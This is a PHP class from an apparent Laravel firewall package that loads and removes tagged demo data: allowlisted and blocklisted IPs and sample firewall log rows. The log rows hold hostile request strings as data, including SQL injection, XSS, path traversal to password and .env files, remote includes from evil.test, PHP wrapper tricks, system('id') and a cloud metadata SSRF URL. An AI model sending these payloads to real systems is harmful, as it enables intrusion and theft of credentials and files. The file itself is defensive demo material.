<?php

namespace Larafire\Support;

use Illuminate\Support\Facades\Schema;
use Larafire\Models\FirewallIp;
use Larafire\Models\FirewallIpHistory;
use Larafire\Models\FirewallLog;

/**
 * Deterministic demo dataset. Every row is tagged so load/remove stay exact.
 */
class FakeData
{
    public const REASON_PREFIX = '[larafire-fake] ';

    public const USER_AGENT = 'LarafireFakeData/1.0';

    /**
     * @return array{ips: int, logs: int}
     */
    public function load(): array
    {
        $this->remove();

        $userId = larafire_user_model()::query()->value('id');
        $baseUrl = rtrim((string) config('app.url', url('/')), '/');
        $now = now();

        $ips = 0;
        foreach ($this->ipDefinitions() as $row) {
            FirewallIp::query()->updateOrCreate(
                ['ip' => $row['ip'], 'type' => $row['type']],
                [
                    'reason' => self::REASON_PREFIX.$row['reason'],
                    'blocked_until' => $row['blocked_until'] ?? null,
                    'is_manual' => $row['is_manual'] ?? true,
                    'created_by' => $userId,
                ],
            );
            $ips++;
        }

        $definitions = $this->logDefinitions($baseUrl);
        $total = count($definitions);
        $hasChannel = Schema::hasColumn('firewall_logs', 'channel');
        $logs = [];

        foreach ($definitions as $index => $row) {
            $entry = [
                'ip' => $row['ip'],
                'level' => $row['level'],
                'middleware' => $row['middleware'],
                'user_id' => null,
                'url' => $row['url'],
                'method' => $row['method'],
                'user_agent' => self::USER_AGENT,
                'request' => json_encode($row['request'] ?? [], JSON_THROW_ON_ERROR),
                'headers' => json_encode([
                    'accept' => 'text/html,application/xhtml+xml',
                    'user-agent' => self::USER_AGENT,
                    'x-larafire-fake' => '1',
                ], JSON_THROW_ON_ERROR),
                'response_code' => $row['response_code'] ?? 403,
                'created_at' => $now->copy()->subHours($total - $index),
                'updated_at' => $now,
            ];

            if ($hasChannel) {
                $entry['channel'] = $row['channel'] ?? 'web';
            }

            $logs[] = $entry;
        }

        foreach (array_chunk($logs, 50) as $chunk) {
            FirewallLog::query()->insert($chunk);
        }

        return ['ips' => $ips, 'logs' => count($logs)];
    }

    /**
     * @return array{ips: int, logs: int}
     */
    public function remove(): array
    {
        // Demo rows leave no trace: remove them for good (deleted ones too) with their history.
        $fake = FirewallIp::withTrashed()->where('reason', 'like', self::REASON_PREFIX.'%');
        $ids = (clone $fake)->pluck('id');
        $ips = (clone $fake)->whereNull('deleted_at')->count();
        (clone $fake)->forceDelete();

        if ($ids->isNotEmpty() && Schema::hasTable('firewall_ip_histories')) {
            foreach ($ids->chunk(500) as $chunk) {
                FirewallIpHistory::query()->whereIn('firewall_ip_id', $chunk)->toBase()->delete();
            }
        }

        $logs = FirewallLog::query()
            ->where('user_agent', self::USER_AGENT)
            ->delete();

        return ['ips' => $ips, 'logs' => $logs];
    }

    /**
     * @return array{ips: int, logs: int}
     */
    public function counts(): array
    {
        return [
            'ips' => FirewallIp::query()->where('reason', 'like', self::REASON_PREFIX.'%')->count(),
            'logs' => FirewallLog::query()->where('user_agent', self::USER_AGENT)->count(),
        ];
    }

    /**
     * @return list<array{ip: string, type: string, reason: string, blocked_until?: \Carbon\Carbon|null, is_manual?: bool}>
     */
    protected function ipDefinitions(): array
    {
        return [
            ['ip' => '198.51.100.10', 'type' => FirewallIp::TYPE_WHITELIST, 'reason' => 'Trusted office network', 'blocked_until' => null],
            ['ip' => '198.51.100.11', 'type' => FirewallIp::TYPE_WHITELIST, 'reason' => 'CI runner allowlist', 'blocked_until' => null],
            ['ip' => '198.51.100.12', 'type' => FirewallIp::TYPE_WHITELIST, 'reason' => 'Partner API gateway', 'blocked_until' => null],
            ['ip' => '198.51.100.13', 'type' => FirewallIp::TYPE_WHITELIST, 'reason' => 'Developer VPN', 'blocked_until' => null],
            ['ip' => '198.51.100.14', 'type' => FirewallIp::TYPE_WHITELIST, 'reason' => 'Staging bastion', 'blocked_until' => null],

            ['ip' => '203.0.113.10', 'type' => FirewallIp::TYPE_BLACKLIST, 'reason' => 'Persistent SQLi scanner', 'blocked_until' => now()->addDays(2)],
            ['ip' => '203.0.113.20', 'type' => FirewallIp::TYPE_BLACKLIST, 'reason' => 'XSS payload flood', 'blocked_until' => now()->addDays(1)],
            ['ip' => '203.0.113.30', 'type' => FirewallIp::TYPE_BLACKLIST, 'reason' => 'Brute-force login attempts', 'blocked_until' => now()->addHours(12)],
            ['ip' => '203.0.113.40', 'type' => FirewallIp::TYPE_BLACKLIST, 'reason' => 'LFI path traversal probes', 'blocked_until' => now()->addDays(3)],
            ['ip' => '203.0.113.50', 'type' => FirewallIp::TYPE_BLACKLIST, 'reason' => 'Known bot / crawler abuse', 'blocked_until' => null],
            ['ip' => '203.0.113.60', 'type' => FirewallIp::TYPE_BLACKLIST, 'reason' => 'RFI remote include attempts', 'blocked_until' => now()->addDays(5)],
            ['ip' => '203.0.113.70', 'type' => FirewallIp::TYPE_BLACKLIST, 'reason' => 'PHP wrapper exploit', 'blocked_until' => now()->addDays(1)],
            ['ip' => '203.0.113.80', 'type' => FirewallIp::TYPE_BLACKLIST, 'reason' => 'Session fixation scanner', 'blocked_until' => now()->addHours(6)],
            ['ip' => '203.0.113.90', 'type' => FirewallIp::TYPE_BLACKLIST, 'reason' => 'Malicious referrer spam', 'blocked_until' => now()->addDays(2)],
            ['ip' => '203.0.113.100', 'type' => FirewallIp::TYPE_BLACKLIST, 'reason' => 'URL injection attempts', 'blocked_until' => null],
            ['ip' => '203.0.113.110', 'type' => FirewallIp::TYPE_BLACKLIST, 'reason' => 'Manual security review', 'blocked_until' => now()->addWeek()],
            ['ip' => '203.0.113.120', 'type' => FirewallIp::TYPE_BLACKLIST, 'reason' => 'Auto-blocked by firewall', 'blocked_until' => now()->addDays(4)],
        ];
    }

    /**
     * @return list<array{ip: string, level: string, middleware: string, url: string, method: string, channel?: string, request?: array<string, mixed>, response_code?: int}>
     */
    protected function logDefinitions(string $baseUrl): array
    {
        $rows = [
            ['ip' => '203.0.113.10', 'level' => 'high', 'middleware' => 'sqli', 'url' => $baseUrl.'/search?id=1+UNION+SELECT+null--', 'method' => 'GET', 'request' => ['id' => '1 UNION SELECT null--']],
            ['ip' => '203.0.113.10', 'level' => 'high', 'middleware' => 'sqli', 'url' => $baseUrl.'/products?id=1+OR+1=1', 'method' => 'GET', 'request' => ['id' => '1 OR 1=1']],
            ['ip' => '203.0.113.10', 'level' => 'high', 'middleware' => 'sqli', 'url' => $baseUrl.'/api/users?filter=1;%20DROP%20TABLE%20users', 'method' => 'GET', 'channel' => 'api'],
            ['ip' => '203.0.113.10', 'level' => 'high', 'middleware' => 'sqli', 'url' => $baseUrl.'/admin/reports?sort=id);--', 'method' => 'GET'],
            ['ip' => '203.0.113.10', 'level' => 'high', 'middleware' => 'sqli', 'url' => $baseUrl.'/search?q=%27%20OR%20%271%27%3D%271', 'method' => 'GET'],
            ['ip' => '203.0.113.10', 'level' => 'high', 'middleware' => 'sqli', 'url' => $baseUrl.'/api/v1/orders?id=1%20AND%20SLEEP(5)', 'method' => 'GET', 'channel' => 'api'],
            ['ip' => '203.0.113.10', 'level' => 'high', 'middleware' => 'sqli', 'url' => $baseUrl.'/legacy?cat=1+UNION+ALL+SELECT+null,null--', 'method' => 'GET'],
            ['ip' => '203.0.113.10', 'level' => 'high', 'middleware' => 'sqli', 'url' => $baseUrl.'/export?table=users%20WHERE%201=1', 'method' => 'GET'],

            ['ip' => '203.0.113.20', 'level' => 'medium', 'middleware' => 'xss', 'url' => $baseUrl.'/comment', 'method' => 'POST', 'request' => ['body' => '<script>alert("xss")</script>']],
            ['ip' => '203.0.113.20', 'level' => 'medium', 'middleware' => 'xss', 'url' => $baseUrl.'/profile', 'method' => 'POST', 'request' => ['bio' => '<img src=x onerror=alert(1)>']],
            ['ip' => '203.0.113.20', 'level' => 'medium', 'middleware' => 'xss', 'url' => $baseUrl.'/search?q=%3Csvg%2Fonload%3Dalert(1)%3E', 'method' => 'GET'],
            ['ip' => '203.0.113.20', 'level' => 'medium', 'middleware' => 'xss', 'url' => $baseUrl.'/feedback', 'method' => 'POST', 'request' => ['message' => '"><script>document.cookie</script>']],
            ['ip' => '203.0.113.20', 'level' => 'medium', 'middleware' => 'xss', 'url' => $baseUrl.'/api/comments', 'method' => 'POST', 'channel' => 'api', 'request' => ['html' => '<iframe src="javascript:alert(1)">']],

            ['ip' => '203.0.113.30', 'level' => 'medium', 'middleware' => 'login', 'url' => $baseUrl.'/login', 'method' => 'POST', 'request' => ['email' => 'attacker@example.com']],
            ['ip' => '203.0.113.30', 'level' => 'medium', 'middleware' => 'login', 'url' => $baseUrl.'/login', 'method' => 'POST', 'request' => ['email' => 'admin@example.com']],
            ['ip' => '203.0.113.30', 'level' => 'medium', 'middleware' => 'login', 'url' => $baseUrl.'/login', 'method' => 'POST', 'request' => ['email' => 'root@evil.test']],
            ['ip' => '203.0.113.30', 'level' => 'medium', 'middleware' => 'login', 'url' => $baseUrl.'/login', 'method' => 'POST', 'request' => ['email' => 'test@test.com']],
            ['ip' => '203.0.113.30', 'level' => 'medium', 'middleware' => 'login', 'url' => $baseUrl.'/admin/login', 'method' => 'POST', 'request' => ['email' => 'hacker@mailinator.com']],

            ['ip' => '203.0.113.40', 'level' => 'high', 'middleware' => 'lfi', 'url' => $baseUrl.'/download?file=../../etc/passwd', 'method' => 'GET'],
            ['ip' => '203.0.113.40', 'level' => 'high', 'middleware' => 'lfi', 'url' => $baseUrl.'/view?path=....//....//etc/shadow', 'method' => 'GET'],
            ['ip' => '203.0.113.40', 'level' => 'high', 'middleware' => 'lfi', 'url' => $baseUrl.'/asset?name=../../../.env', 'method' => 'GET'],

            ['ip' => '203.0.113.50', 'level' => 'low', 'middleware' => 'bot', 'url' => $baseUrl.'/', 'method' => 'GET', 'channel' => 'web'],
            ['ip' => '203.0.113.50', 'level' => 'low', 'middleware' => 'bot', 'url' => $baseUrl.'/robots.txt', 'method' => 'GET'],
            ['ip' => '203.0.113.50', 'level' => 'low', 'middleware' => 'agent', 'url' => $baseUrl.'/wp-admin/install.php', 'method' => 'GET'],

            ['ip' => '203.0.113.60', 'level' => 'high', 'middleware' => 'rfi', 'url' => $baseUrl.'/include?page=http://evil.test/shell.txt', 'method' => 'GET'],
            ['ip' => '203.0.113.60', 'level' => 'high', 'middleware' => 'rfi', 'url' => $baseUrl.'/load?url=https://evil.test/payload.php', 'method' => 'GET'],

            ['ip' => '203.0.113.70', 'level' => 'high', 'middleware' => 'php', 'url' => $baseUrl.'/debug?code=php://filter/convert.base64-encode/resource=index.php', 'method' => 'GET'],
            ['ip' => '203.0.113.70', 'level' => 'high', 'middleware' => 'php', 'url' => $baseUrl.'/tool?input=expect://id', 'method' => 'GET'],

            ['ip' => '203.0.113.80', 'level' => 'medium', 'middleware' => 'session', 'url' => $baseUrl.'/account', 'method' => 'GET'],
            ['ip' => '203.0.113.80', 'level' => 'medium', 'middleware' => 'session', 'url' => $baseUrl.'/checkout', 'method' => 'POST'],

            ['ip' => '203.0.113.90', 'level' => 'low', 'middleware' => 'referrer', 'url' => $baseUrl.'/promo', 'method' => 'GET'],
            ['ip' => '203.0.113.100', 'level' => 'medium', 'middleware' => 'url', 'url' => $baseUrl.'/%0d%0aInjected-Header:%20evil', 'method' => 'GET'],

            ['ip' => '203.0.113.110', 'level' => 'medium', 'middleware' => 'swear', 'url' => $baseUrl.'/forum/post', 'method' => 'POST', 'request' => ['body' => 'blocked language sample']],
            ['ip' => '203.0.113.120', 'level' => 'high', 'middleware' => 'ip', 'url' => $baseUrl.'/api/v1/auth/token', 'method' => 'POST', 'channel' => 'api'],

            ['ip' => '203.0.113.20', 'level' => 'medium', 'middleware' => 'xss', 'url' => $baseUrl.'/mobile/feed', 'method' => 'GET', 'channel' => 'mobile'],
            ['ip' => '203.0.113.30', 'level' => 'medium', 'middleware' => 'login', 'url' => $baseUrl.'/mobile/login', 'method' => 'POST', 'channel' => 'mobile', 'request' => ['email' => 'mobile-attacker@example.com']],
            ['ip' => '198.51.100.99', 'level' => 'low', 'middleware' => 'bot', 'url' => $baseUrl.'/sitemap.xml', 'method' => 'GET'],
            ['ip' => '198.51.100.98', 'level' => 'medium', 'middleware' => 'url', 'url' => $baseUrl.'/redirect?to=javascript:alert(1)', 'method' => 'GET'],
            ['ip' => '198.51.100.97', 'level' => 'high', 'middleware' => 'lfi', 'url' => $baseUrl.'/files?name=/proc/self/environ', 'method' => 'GET'],
            ['ip' => '198.51.100.96', 'level' => 'medium', 'middleware' => 'agent', 'url' => $baseUrl.'/.env', 'method' => 'GET'],
            ['ip' => '198.51.100.95', 'level' => 'low', 'middleware' => 'referrer', 'url' => $baseUrl.'/landing', 'method' => 'GET'],
            ['ip' => '198.51.100.94', 'level' => 'high', 'middleware' => 'sqli', 'url' => $baseUrl.'/api/search?q=1%27%3B--', 'method' => 'GET', 'channel' => 'api'],
            ['ip' => '198.51.100.93', 'level' => 'medium', 'middleware' => 'xss', 'url' => $baseUrl.'/api/notes', 'method' => 'POST', 'channel' => 'api', 'request' => ['note' => '<script>fetch("//evil")</script>']],
            ['ip' => '198.51.100.92', 'level' => 'high', 'middleware' => 'rfi', 'url' => $baseUrl.'/widget?src=ftp://evil.test/a.php', 'method' => 'GET'],
            ['ip' => '198.51.100.91', 'level' => 'medium', 'middleware' => 'session', 'url' => $baseUrl.'/api/session/renew', 'method' => 'POST', 'channel' => 'api'],
            ['ip' => '198.51.100.90', 'level' => 'low', 'middleware' => 'bot', 'url' => $baseUrl.'/api/health', 'method' => 'GET', 'channel' => 'api'],
            ['ip' => '203.0.113.15', 'level' => 'high', 'middleware' => 'php', 'url' => $baseUrl.'/eval?cmd=system(%27id%27)', 'method' => 'GET'],
            ['ip' => '203.0.113.25', 'level' => 'medium', 'middleware' => 'swear', 'url' => $baseUrl.'/chat/send', 'method' => 'POST', 'channel' => 'mobile'],
            ['ip' => '203.0.113.35', 'level' => 'high', 'middleware' => 'ip', 'url' => $baseUrl.'/admin', 'method' => 'GET'],
            ['ip' => '203.0.113.45', 'level' => 'medium', 'middleware' => 'url', 'url' => $baseUrl.'/go?u=http://169.254.169.254/latest/meta-data/', 'method' => 'GET'],
            ['ip' => '203.0.113.55', 'level' => 'low', 'middleware' => 'agent', 'url' => $baseUrl.'/favicon.ico', 'method' => 'GET'],
            ['ip' => '203.0.113.65', 'level' => 'high', 'middleware' => 'lfi', 'url' => $baseUrl.'/preview?tpl=../../../../windows/win.ini', 'method' => 'GET'],
            ['ip' => '203.0.113.75', 'level' => 'medium', 'middleware' => 'login', 'url' => $baseUrl.'/api/v1/auth/login', 'method' => 'POST', 'channel' => 'api', 'request' => ['email' => 'api-brute@example.com']],
            ['ip' => '203.0.113.85', 'level' => 'high', 'middleware' => 'xss', 'url' => $baseUrl.'/search?q=%3Cbody%20onload%3Dalert(1)%3E', 'method' => 'GET'],
            ['ip' => '203.0.113.95', 'level' => 'medium', 'middleware' => 'referrer', 'url' => $baseUrl.'/affiliate', 'method' => 'GET'],
            ['ip' => '203.0.113.105', 'level' => 'high', 'middleware' => 'sqli', 'url' => $baseUrl.'/users?id=1%20UNION%20SELECT%20password%20FROM%20users--', 'method' => 'GET'],
        ];

        return $rows;
    }
}
